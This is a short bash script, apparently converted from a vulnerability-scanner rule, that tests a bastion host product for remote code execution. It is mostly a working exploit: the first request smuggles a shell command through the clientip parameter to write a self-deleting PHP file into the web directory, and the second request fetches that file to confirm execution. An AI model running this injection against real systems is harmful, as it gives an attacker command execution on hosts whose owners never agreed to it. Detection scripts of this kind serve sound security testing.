#!/bin/bash
# Converted from pocs\qilin-bastion-host-rce.yml

r2="randomLowercase(10)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/get_luser_by_sshport.php?clientip=1;echo%20"<?php%20echo%20md5($r2);unlink(__FILE__);?>">/opt/freesvr/web/htdocs/freesvr/audit/$r2.php;&clientport=1"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/$r2.php"
